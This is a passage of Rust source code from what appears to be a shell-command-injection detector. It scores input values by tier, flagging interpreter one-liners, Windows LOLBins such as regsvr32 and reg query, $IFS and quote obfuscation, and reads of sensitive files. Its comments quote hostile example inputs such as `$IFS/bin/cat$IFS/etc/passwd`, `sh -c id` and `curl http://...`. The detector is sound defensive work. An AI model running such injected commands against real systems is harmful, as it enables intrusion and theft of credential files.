            if cmd == b"eval" && args.first().is_some_and(|a| a.norm.as_ref() == b"at") {
                return;
            }
            if !has_args && !has_redir && requires_args_or_redir(cmd) && !is_abs_bin {
                return;
            }
            if !has_args
                && !has_redir
                && !is_abs_bin
                && !matches!(cmd, b"id" | b"whoami" | b"uname")
            {
                return;
            }
            if secondary
                && !primary
                && has_args
                && !has_redir
                && !has_sensitive_arg
                && !is_abs_bin
                && !args[0].norm.starts_with(b"-")
            {
                return;
            }
            if secondary
                && !primary
                && !has_args
                && !has_redir
                && !node.has_trailing_sep
                && !node.preceded_by_sep
            {
                return;
            }
            if has_redir
                || has_sensitive_arg
                || is_abs_bin
                || has_plausible_arg
                || primary
                || (node.preceded_by_sep && matches!(cmd, b"id" | b"whoami" | b"uname"))
            {
                let mut tier = if primary
                    || has_redir
                    || has_sensitive_arg
                    || is_abs_bin
                    || (node.preceded_by_sep && cmd == b"id")
                {
                    Tier::High
                } else {
                    Tier::Medium
                };
                if local_noise && tier == Tier::Medium && !is_abs_bin && !has_sensitive_arg {
                    tier = Tier::Low;
                }
                update_best(
                    best,
                    Finding {
                        tier,
                        construct: if tier == Tier::High {
                            "shell.command_chain"
                        } else {
                            "shell.command_fragment"
                        },
                        context: "group",
                        span: node.span.clone(),
                    },
                );
            }
        }

        CmdRelation::Start => {
            // Every verdict below is High, which local noise may not drop (#159).
            // Bare command at start of value (no preceding separator):
            // 1. Absolute system binary path (`/bin/id`, `/usr/bin/id;`, `/bin/sh -c ...`)
            if is_abs_bin {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 2. Shell interpreter with explicit execution flag (`cmd.exe /c whoami`, `sh -c id`, `bash -i ...`),
            //    or standalone scripting-interpreter one-liner (`python -c ...`, `perl -e ...`, `ruby -e ...`,
            //    `lua -e ...`, `php -r ...`, `node -e ...`, `awk 'BEGIN{...}'`), or Windows LOLBins
            //    (`reg query HKLM\...`, `regsvr32 /s /i:...`).
            let has_script_exec_flag = (matches!(cmd, b"python" | b"python2" | b"python3")
                && args.len() >= 2
                && args.iter().any(|a| a.norm.as_ref() == b"-c"))
                || (matches!(cmd, b"perl" | b"ruby" | b"lua" | b"node")
                    && args.len() >= 2
                    && args.iter().any(|a| a.norm.as_ref() == b"-e"))
                || (cmd == b"php"
                    && args.len() >= 2
                    && args.iter().any(|a| a.norm.as_ref() == b"-r"))
                || (matches!(cmd, b"awk" | b"gawk" | b"nawk")
                    && args.iter().any(|a| {
                        contains_ci(&a.norm, b"begin")
                            || contains_ci(&a.norm, b"system(")
                            || contains_ci(&a.norm, b"/inet/")
                    }))
                || (matches!(cmd, b"reg" | b"reg.exe")
                    && args.len() >= 2
                    && (args[0].norm.eq_ignore_ascii_case(b"query")
                        || args[0].norm.eq_ignore_ascii_case(b"add")
                        || args[0].norm.eq_ignore_ascii_case(b"save")
                        || args[0].norm.eq_ignore_ascii_case(b"export")
                        || args[0].norm.eq_ignore_ascii_case(b"delete"))
                    && args.iter().skip(1).any(|a| {
                        contains_ci(&a.norm, b"hklm")
                            || contains_ci(&a.norm, b"hkcu")
                            || contains_ci(&a.norm, b"hkey_")
                    }))
                || (matches!(cmd, b"regsvr32" | b"regsvr32.exe")
                    && args.iter().any(|a| {
                        a.norm.eq_ignore_ascii_case(b"/s")
                            || contains_ci(&a.norm, b"/i:")
                            || contains_ci(&a.norm, b"scrobj.dll")
                    }));
            if (has_shell_exec_flag && args.len() >= 2) || has_script_exec_flag {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 3. `$IFS`-prefixed or obfuscated dangerous command (`$IFS/bin/cat$IFS/etc/passwd`, `c'a't /etc/passwd`, `$'\x69\x64'`)
            if (cmd_word.after_ifs || cmd_word.obfuscated)
                && (primary || (secondary && (has_args || has_redir || cmd == b"id")))
                && (!requires_args_or_redir(cmd) || has_args || has_redir)
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 4. Bare dangerous command targeting a sensitive file/URL or with redirection (`cat /etc/passwd`, `cat</etc/passwd`, `curl http://...`).
            // `ping` never takes an HTTP(S) URL, avoiding prose like `ping event from https://...`.
            let has_effective_sensitive_arg = if cmd == b"ping" {
                args.iter().any(|a| is_sensitive_file_target(&a.norm))
            } else {
                has_sensitive_arg
            };
            // As after a separator, a redirection is no evidence beside an
            // unclosed quote (a syntax error).
            if (primary && (has_effective_sensitive_arg || (has_redir && !node.has_unclosed_quote)))
                || (cmd == b"type" && args.iter().any(|a| is_sensitive_file_target(&a.norm)))
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
                return;
            }
            // 5. Bare command followed immediately by trailing separator (`whoami;`, `id|...`)
            if node.has_trailing_sep
                && (matches!(cmd, b"whoami" | b"uname") || (primary && has_plausible_arg))
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.command_chain",
                        context,
                        span: node.span.clone(),
                    },
                );
            }
        }
    }
}
